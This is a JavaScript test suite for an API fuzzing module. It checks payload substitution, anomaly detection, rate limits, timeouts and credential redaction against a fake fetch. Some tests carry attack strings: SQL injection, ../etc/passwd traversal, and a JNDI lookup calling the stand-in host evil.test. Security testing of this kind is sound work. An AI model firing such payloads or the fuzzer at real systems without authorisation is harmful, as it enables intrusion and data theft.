// Offline tests for lib/host/api-fuzz.js.
//
// Every fuzz run injects a fake fetch; the module never touches the network.
// The fake responses cover status/length/reflection/signature anomalies,
// malformed bodies, oversized bodies, aborts, timeouts and transport failures
// so the engine stays total and bounded.
import test from 'node:test';
import assert from 'node:assert/strict';

import { createApiFuzz } from '../lib/host/api-fuzz.js';

const CATEGORIES = [
  'sqli',
  'xss',
  'lfi',
  'ssrf',
  'nosql',
  'redirect',
  'traversal',
  'idor',
  'format',
];

const MAX_BODY_BYTES = 2 * 1024 * 1024;

function makeResponse({ status = 200, body = '' } = {}) {
  return {
    status,
    async text() {
      return typeof body === 'string' ? body : String(body);
    },
  };
}

function fakeFetch(handler) {
  const calls = [];
  const impl = async (target, options = {}) => {
    const call = {
      url: String(target),
      method: String(options.method || 'GET').toUpperCase(),
      headers: { ...(options.headers || {}) },
      body: options.body,
      redirect: options.redirect,
      signal: options.signal,
    };
    calls.push(call);
    return handler(call, calls.length - 1);
  };
  impl.calls = calls;
  return impl;
}

function queryOf(call, name) {
  return new URL(call.url).searchParams.get(name);
}

function jsonOf(call) {
  return JSON.parse(String(call.body));
}

/* ------------------------------- catalogue ------------------------------ */

test('catalog exposes every category with unique built-in payloads', () => {
  const { catalog } = createApiFuzz();
  const first = catalog();
  assert.deepEqual(Object.keys(first.categories).sort(), [...CATEGORIES].sort());
  for (const name of CATEGORIES) {
    const list = first.categories[name];
    assert.ok(Array.isArray(list), `${name} must be an array`);
    assert.ok(list.length >= 15, `${name} needs at least 15 payloads, got ${list.length}`);
    assert.equal(new Set(list).size, list.length, `${name} payloads must be unique`);
    assert.ok(list.every(item => typeof item === 'string' && item.length > 0));
  }

  // Callers must not be able to mutate the shared catalogue.
  first.categories.sqli.push('mutated');
  assert.ok(!catalog().categories.sqli.includes('mutated'));
});

test('explicit payloads override the category and are deduplicated', async () => {
  const impl = fakeFetch(() => makeResponse({ body: 'ok' }));
  const result = await createApiFuzz({ fetchImpl: impl }).fuzz({
    url: 'https://target.test/api',
    location: 'query',
    parameter: 'q',
    payloads: ['one', 'two', 'one'],
    ratePerSecond: 50,
  });

  assert.equal(result.ok, true);
  assert.equal(impl.calls.length, 3); // baseline + two unique payloads
  assert.equal(result.results.length, 2);
  assert.deepEqual(result.results.map(item => item.payload), ['one', 'two']);
  assert.deepEqual(
    impl.calls.slice(1).map(call => queryOf(call, 'q')),
    ['one', 'two'],
  );
});

/* ------------------------------ substitution ---------------------------- */

test('query substitution replaces one parameter and keeps the others', async () => {
  const impl = fakeFetch(() => makeResponse({ body: 'ok' }));
  const payload = "' OR 1=1--";
  const result = await createApiFuzz({ fetchImpl: impl }).fuzz({
    url: 'https://target.test/api?keep=1&q=old',
    method: 'GET',
    location: 'query',
    parameter: 'q',
    payloads: [payload],
    ratePerSecond: 50,
  });

  assert.equal(result.ok, true);
  assert.equal(result.baseUrl, 'https://target.test/api?keep=1&q=old');
  assert.equal(result.summary.requests, 2);
  assert.equal(result.summary.anomalies, 0);
  assert.equal(impl.calls.length, 2);
  assert.equal(impl.calls[0].redirect, 'manual');
  assert.equal(impl.calls[0].method, 'GET');
  assert.equal(queryOf(impl.calls[0], 'q'), 'dsh-baseline');
  assert.equal(queryOf(impl.calls[0], 'keep'), '1');
  assert.equal(queryOf(impl.calls[1], 'q'), payload);
  assert.equal(queryOf(impl.calls[1], 'keep'), '1');
  assert.equal(result.results[0].status, 200);
  assert.equal(result.results[0].length, 2);
  assert.equal(queryOf({ url: result.results[0].url }, 'q'), payload);
});

test('path substitution handles {parameter}, FUZZ and appends when absent', async () => {
  const runs = [
    {
      url: 'https://target.test/api/items/{id}',
      parameter: 'id',
      payload: '../etc/passwd',
      baselinePath: '/api/items/dsh-baseline',
      path: '/api/items/..%2Fetc%2Fpasswd',
    },
    {
      url: 'https://target.test/api/FUZZ/items',
      parameter: 'id',
      payload: 'FUZZED',
      baselinePath: '/api/dsh-baseline/items',
      path: '/api/FUZZED/items',
    },
    {
      url: 'https://target.test/api/items',
      parameter: 'id',
      payload: 'appended',
      baselinePath: '/api/items/dsh-baseline',
      path: '/api/items/appended',
    },
  ];

  for (const run of runs) {
    const impl = fakeFetch(() => makeResponse({ body: 'ok' }));
    const result = await createApiFuzz({ fetchImpl: impl }).fuzz({
      url: run.url,
      location: 'path',
      parameter: run.parameter,
      payloads: [run.payload],
      ratePerSecond: 50,
    });
    assert.equal(result.ok, true, run.url);
    assert.equal(impl.calls.length, 2);
    assert.equal(new URL(impl.calls[0].url).pathname, run.baselinePath);
    assert.equal(new URL(impl.calls[1].url).pathname, run.path);
    assert.equal(new URL(result.results[0].url).pathname, run.path);
  }
});

test('an unencodable path payload is reported without aborting the run', async () => {
  const impl = fakeFetch(() => makeResponse({ body: 'ok' }));
  const result = await createApiFuzz({ fetchImpl: impl }).fuzz({
    url: 'https://target.test/api/FUZZ',
    location: 'path',
    parameter: 'id',
    payloads: ['\uD800', 'ok'],
    ratePerSecond: 50,
  });

  assert.equal(result.ok, true);
  assert.equal(impl.calls.length, 2); // baseline plus the encodable payload
  assert.equal(result.results.length, 2);
  const invalid = result.results.find(item => item.error === 'invalid-request');
  assert.ok(invalid, 'the unencodable payload must be reported');
  assert.equal(invalid.payload, '\uD800');
  assert.equal(invalid.status, 0);
});

test('body substitution supports JSON objects, JSON strings and form bodies', async () => {
  const objectImpl = fakeFetch(() => makeResponse({ body: 'ok' }));
  const objectRun = await createApiFuzz({ fetchImpl: objectImpl }).fuzz({
    url: 'https://target.test/api',
    method: 'POST',
    location: 'body',
    parameter: 'q',
    body: { q: 'old', keep: true },
    payloads: ['P1'],
    ratePerSecond: 50,
  });
  assert.equal(objectRun.ok, true);
  assert.equal(objectImpl.calls[0].method, 'POST');
  assert.equal(objectImpl.calls[0].headers['content-type'], 'application/json');
  assert.deepEqual(jsonOf(objectImpl.calls[0]), { q: 'dsh-baseline', keep: true });
  assert.deepEqual(jsonOf(objectImpl.calls[1]), { q: 'P1', keep: true });

  const stringImpl = fakeFetch(() => makeResponse({ body: 'ok' }));
  await createApiFuzz({ fetchImpl: stringImpl }).fuzz({
    url: 'https://target.test/api',
    method: 'PUT',
    location: 'body',
    parameter: 'q',
    contentType: 'application/json',
    body: '{"q":"old","keep":1}',
    payloads: ['P2'],
    ratePerSecond: 50,
  });
  assert.deepEqual(jsonOf(stringImpl.calls[0]), { q: 'dsh-baseline', keep: 1 });
  assert.deepEqual(jsonOf(stringImpl.calls[1]), { q: 'P2', keep: 1 });

  const formImpl = fakeFetch(() => makeResponse({ body: 'ok' }));
  await createApiFuzz({ fetchImpl: formImpl }).fuzz({
    url: 'https://target.test/api',
    method: 'POST',
    location: 'body',
    parameter: 'q',
    contentType: 'application/x-www-form-urlencoded',
    body: 'q=old&keep=1',
    payloads: ['a b&c'],
    ratePerSecond: 50,
  });
  const baselineForm = new URLSearchParams(String(formImpl.calls[0].body));
  const payloadForm = new URLSearchParams(String(formImpl.calls[1].body));
  assert.equal(formImpl.calls[0].headers['content-type'], 'application/x-www-form-urlencoded');
  assert.equal(baselineForm.get('q'), 'dsh-baseline');
  assert.equal(payloadForm.get('q'), 'a b&c');
  assert.equal(payloadForm.get('keep'), '1');
});

test('body location promotes GET to POST and creates a default JSON body', async () => {
  const impl = fakeFetch(() => makeResponse({ body: 'ok' }));
  const result = await createApiFuzz({ fetchImpl: impl }).fuzz({
    url: 'https://target.test/api',
    location: 'body',
    parameter: 'q',
    payloads: ['P3'],
    ratePerSecond: 50,
  });

  assert.equal(result.ok, true);
  assert.equal(impl.calls[0].method, 'POST');
  assert.deepEqual(jsonOf(impl.calls[0]), { q: 'dsh-baseline' });
  assert.deepEqual(jsonOf(impl.calls[1]), { q: 'P3' });
});

test('header substitution sends the payload and redacts secrets from output', async () => {
  const impl = fakeFetch(() => makeResponse({ body: 'ok' }));
  const payload = '${jndi:ldap://evil.test/a}';
  const result = await createApiFuzz({ fetchImpl: impl }).fuzz({
    url: 'https://target.test/api?access_token=topsecret',
    location: 'header',
    parameter: 'X-Fuzz',
    headers: {
      Authorization: 'Bearer supersecret',
      Cookie: 'sid=cookievalue',
    },
    payloads: [payload],
    ratePerSecond: 50,
  });

  assert.equal(result.ok, true);
  assert.equal(impl.calls[0].headers['x-fuzz'], 'dsh-baseline');
  assert.equal(impl.calls[1].headers['x-fuzz'], payload);
  // The supplied credentials are forwarded to the target on purpose ...
  assert.equal(impl.calls[1].headers.authorization, 'Bearer supersecret');
  assert.equal(impl.calls[1].headers.cookie, 'sid=cookievalue');

  // ... but never echoed back or persisted in results.
  const serialized = JSON.stringify(result);
  for (const secret of ['supersecret', 'cookievalue', 'topsecret']) {
    assert.ok(!serialized.includes(secret), `result leaked ${secret}`);
  }
  assert.match(result.baseUrl, /access_token=<redacted>/);
  assert.match(result.results[0].url, /access_token=<redacted>/);
});

/* ------------------------------- anomalies ------------------------------ */

test('anomaly reasons cover status, length, reflection and error signatures', async () => {
  const payloads = ['status', 'length', 'reflection', 'signature'];
  const impl = fakeFetch(call => {
    const q = queryOf(call, 'q');
    if (q === 'dsh-baseline') return makeResponse({ status: 200, body: 'baseline' });
    if (q === 'status') return makeResponse({ status: 500, body: 'baseline' });
    if (q === 'length') return makeResponse({ status: 200, body: 'x'.repeat(500) });
    if (q === 'reflection') return makeResponse({ status: 200, body: 'echo:reflection' });
    if (q === 'signature') return makeResponse({ status: 200, body: 'Fatal error: boom' });
    return makeResponse({ status: 200, body: 'baseline' });
  });
  const result = await createApiFuzz({ fetchImpl: impl }).fuzz({
    url: 'https://target.test/api',
    location: 'query',
    parameter: 'q',
    payloads,
    ratePerSecond: 50,
  });

  assert.equal(result.ok, true);
  assert.equal(result.results.length, 4);
  const byPayload = new Map(result.anomalies.map(item => [item.payload, item]));
  assert.equal(result.summary.anomalies, result.anomalies.length);

  for (const item of result.anomalies) {
    assert.deepEqual(Object.keys(item).sort(), [
      'durationMs',
      'length',
      'parameter',
      'payload',
      'reason',
      'reflected',
      'status',
    ]);
    assert.equal(item.parameter, 'q');
  }

  assert.match(byPayload.get('status').reason, /status-change/);
  assert.equal(byPayload.get('status').status, 500);
  assert.match(byPayload.get('length').reason, /length-delta/);
  assert.equal(byPayload.get('length').length, 500);
  assert.match(byPayload.get('reflection').reason, /reflection/);
  assert.equal(byPayload.get('reflection').reflected, true);
  assert.match(byPayload.get('signature').reason, /error-signature/);
});

test('a payload slower than three times the baseline is a duration anomaly', async () => {
  const impl = fakeFetch(async (_call, index) => {
    if (index === 0) await new Promise(resolve => setTimeout(resolve, 10));
    if (index === 1) await new Promise(resolve => setTimeout(resolve, 100));
    return makeResponse({ body: 'ok' });
  });
  const result = await createApiFuzz({ fetchImpl: impl }).fuzz({
    url: 'https://target.test/api',
    location: 'query',
    parameter: 'q',
    payloads: ['slow'],
    ratePerSecond: 50,
  });

  assert.equal(result.ok, true);
  assert.equal(result.anomalies.length, 1);
  assert.match(result.anomalies[0].reason, /duration/);
  assert.equal(result.anomalies[0].reflected, false);
});

test('baseline is sent first and disabled baseline still fuzzes', async () => {
  const withBaseline = fakeFetch(() => makeResponse({ body: 'ok' }));
  await createApiFuzz({ fetchImpl: withBaseline }).fuzz({
    url: 'https://target.test/api',
    location: 'query',
    parameter: 'q',
    payloads: ['one'],
    ratePerSecond: 50,
  });
  assert.equal(queryOf(withBaseline.calls[0], 'q'), 'dsh-baseline');

  const withoutBaseline = fakeFetch(() => makeResponse({ body: 'ok' }));
  const result = await createApiFuzz({ fetchImpl: withoutBaseline }).fuzz({
    url: 'https://target.test/api',
    location: 'query',
    parameter: 'q',
    payloads: ['one', 'two'],
    baseline: false,
    ratePerSecond: 50,
  });
  assert.equal(withoutBaseline.calls.length, 2);
  assert.equal(queryOf(withoutBaseline.calls[0], 'q'), 'one');
  assert.equal(result.summary.requests, 2);
  assert.equal(result.summary.anomalies, 0);
});

/* --------------------------- limits and failures ------------------------ */

test('maxRequests bounds requests and marks the run truncated', async () => {
  const payloads = Array.from({ length: 30 }, (_item, index) => `p${index}`);
  const impl = fakeFetch(() => makeResponse({ body: 'ok' }));
  const result = await createApiFuzz({ fetchImpl: impl }).fuzz({
    url: 'https://target.test/api',
    location: 'query',
    parameter: 'q',
    payloads,
    maxRequests: 10,
    ratePerSecond: 50,
  });

  assert.equal(result.ok, true);
  assert.equal(impl.calls.length, 10); // baseline plus nine payloads
  assert.equal(result.results.length, 9);
  assert.equal(result.summary.requests, 10);
  assert.equal(result.summary.truncated, true);
});

test('ratePerSecond paces requests through the token bucket', async () => {
  const payloads = Array.from({ length: 7 }, (_item, index) => `p${index}`);
  const impl = fakeFetch(() => makeResponse({ body: 'ok' }));
  const started = Date.now();
  const result = await createApiFuzz({ fetchImpl: impl }).fuzz({
    url: 'https://target.test/api',
    location: 'query',
    parameter: 'q',
    payloads,
    maxRequests: 20,
    ratePerSecond: 5,
  });
  const elapsed = Date.now() - started;

  assert.equal(result.ok, true);
  assert.equal(impl.calls.length, 8);
  assert.ok(elapsed >= 400, `expected rate limiting to slow the run, took ${elapsed}ms`);
});

test('bounded concurrency never exceeds the configured worker count', async () => {
  let active = 0;
  let peak = 0;
  const impl = fakeFetch(async () => {
    active += 1;
    peak = Math.max(peak, active);
    await new Promise(resolve => setTimeout(resolve, 25));
    active -= 1;
    return makeResponse({ body: 'ok' });
  });
  const result = await createApiFuzz({ fetchImpl: impl }).fuzz({
    url: 'https://target.test/api',
    location: 'query',
    parameter: 'q',
    payloads: ['a', 'b', 'c', 'd'],
    concurrency: 2,
    ratePerSecond: 50,
  });

  assert.equal(result.ok, true);
  assert.equal(impl.calls.length, 5);
  assert.equal(peak, 2);
});

test('five consecutive network errors stop the run', async () => {
  const payloads = Array.from({ length: 10 }, (_item, index) => `p${index}`);
  const impl = fakeFetch(() => {
    throw new Error('boom');
  });
  const result = await createApiFuzz({ fetchImpl: impl }).fuzz({
    url: 'https://target.test/api',
    location: 'query',
    parameter: 'q',
    payloads,
    concurrency: 1,
    baseline: false,
    ratePerSecond: 50,
  });

  assert.equal(impl.calls.length, 5);
  assert.equal(result.ok, true);
  assert.equal(result.summary.requests, 5);
  assert.equal(result.summary.errors, 5);
  assert.equal(result.summary.truncated, true);
  assert.equal(result.error, 'too-many-errors');
  assert.equal(result.results.length, 5);
  assert.ok(result.results.every(item => item.error === 'network'));

  const patient = fakeFetch(() => {
    throw new Error('boom');
  });
  const full = await createApiFuzz({ fetchImpl: patient }).fuzz({
    url: 'https://target.test/api',
    location: 'query',
    parameter: 'q',
    payloads,
    concurrency: 1,
    baseline: false,
    stopOnError: false,
    ratePerSecond: 50,
  });
  assert.equal(patient.calls.length, 10);
  assert.equal(full.ok, true);
  assert.equal(full.error, undefined);
  assert.equal(full.summary.errors, 10);
  assert.equal(full.summary.truncated, false);
});

test('an aborted signal stops a run without throwing', async () => {
  const controller = new AbortController();
  controller.abort();
  const neverCalled = fakeFetch(() => makeResponse({ body: 'ok' }));
  const preAborted = await createApiFuzz({ fetchImpl: neverCalled }).fuzz(
    {
      url: 'https://target.test/api',
      location: 'query',
      parameter: 'q',
      payloads: ['a'],
    },
    { signal: controller.signal },
  );
  assert.equal(preAborted.ok, false);
  assert.equal(preAborted.error, 'aborted');
  assert.equal(neverCalled.calls.length, 0);

  const midRunController = new AbortController();
  const impl = fakeFetch(async (_call, index) => {
    if (index === 1) midRunController.abort();
    await new Promise(resolve => setTimeout(resolve, 5));
    return makeResponse({ body: 'ok' });
  });
  const payloads = Array.from({ length: 10 }, (_item, index) => `p${index}`);
  const result = await createApiFuzz({ fetchImpl: impl }).fuzz(
    {
      url: 'https://target.test/api',
      location: 'query',
      parameter: 'q',
      payloads,
      concurrency: 1,
      ratePerSecond: 50,
    },
    { signal: midRunController.signal },
  );

  assert.equal(result.ok, false);
  assert.equal(result.error, 'aborted');
  assert.ok(result.summary.requests < payloads.length + 1);
  assert.ok(impl.calls.length <= 2);
});

test('per-request timeout is enforced even when fetch ignores the signal', async () => {
  const impl = fakeFetch(() => new Promise(() => {}));
  const started = Date.now();
  const result = await createApiFuzz({ fetchImpl: impl }).fuzz({
    url: 'https://target.test/api',
    location: 'query',
    parameter: 'q',
    payloads: ['a'],
    baseline: false,
    timeoutMs: 25,
    ratePerSecond: 50,
  });

  assert.equal(result.ok, true);
  assert.ok(Date.now() - started >= 15);
  assert.equal(result.summary.errors, 1);
  assert.equal(result.results.length, 1);
  assert.equal(result.results[0].error, 'timeout');
});

test('response bodies are capped at 2 MB and only an excerpt is inspected', async () => {
  const huge = `${'A'.repeat(MAX_BODY_BYTES + 512)}PROBE`;
  const impl = fakeFetch((_call, index) =>
    makeResponse({ status: 200, body: index === 0 ? 'ok' : huge }),
  );
  const result = await createApiFuzz({ fetchImpl: impl }).fuzz({
    url: 'https://target.test/api',
    location: 'query',
    parameter: 'q',
    payloads: ['PROBE'],
    ratePerSecond: 50,
  });

  assert.equal(result.ok, true);
  assert.equal(result.results[0].length, MAX_BODY_BYTES);
  assert.equal(result.anomalies.length, 1);
  assert.equal(result.anomalies[0].reflected, false);
  assert.equal(result.anomalies[0].length, MAX_BODY_BYTES);
});

test('malformed bodies and non-http URLs are rejected without any request', async () => {
  const impl = fakeFetch(() => makeResponse({ body: 'ok' }));
  const api = createApiFuzz({ fetchImpl: impl });
  const base = {
    url: 'https://target.test/api',
    method: 'POST',
    location: 'body',
    parameter: 'q',
    payloads: ['x'],
  };

  for (const body of ['{"q":', 'not json', '[1,2]']) {
    const result = await api.fuzz({ ...base, contentType: 'application/json', body });
    assert.equal(result.ok, false, body);
    assert.equal(result.error, 'invalid-body');
  }

  const plain = await api.fuzz({ ...base, body: 'plain text' });
  assert.equal(plain.ok, false);
  assert.equal(plain.error, 'invalid-body');

  for (const url of ['ftp://target.test/api', 'file:///etc/passwd', 'not a url', 'https://u:p@target.test/']) {
    const result = await api.fuzz({ url, location: 'query', parameter: 'q', payloads: ['x'] });
    assert.equal(result.ok, false, url);
    assert.equal(result.error, 'invalid-url');
  }

  const location = await api.fuzz({
    url: 'https://target.test/api',
    location: 'cookie',
    parameter: 'q',
    payloads: ['x'],
  });
  assert.equal(location.error, 'invalid-location');

  const parameter = await api.fuzz({
    url: 'https://target.test/api',
    location: 'query',
    parameter: '',
    payloads: ['x'],
  });
  assert.equal(parameter.error, 'invalid-parameter');

  const headerParameter = await api.fuzz({
    url: 'https://target.test/api',
    location: 'header',
    parameter: 'bad header',
    payloads: ['x'],
  });
  assert.equal(headerParameter.error, 'invalid-parameter');

  const category = await api.fuzz({
    url: 'https://target.test/api',
    location: 'query',
    parameter: 'q',
    category: 'nope',
  });
  assert.equal(category.error, 'unknown-category');

  assert.equal(impl.calls.length, 0);
});
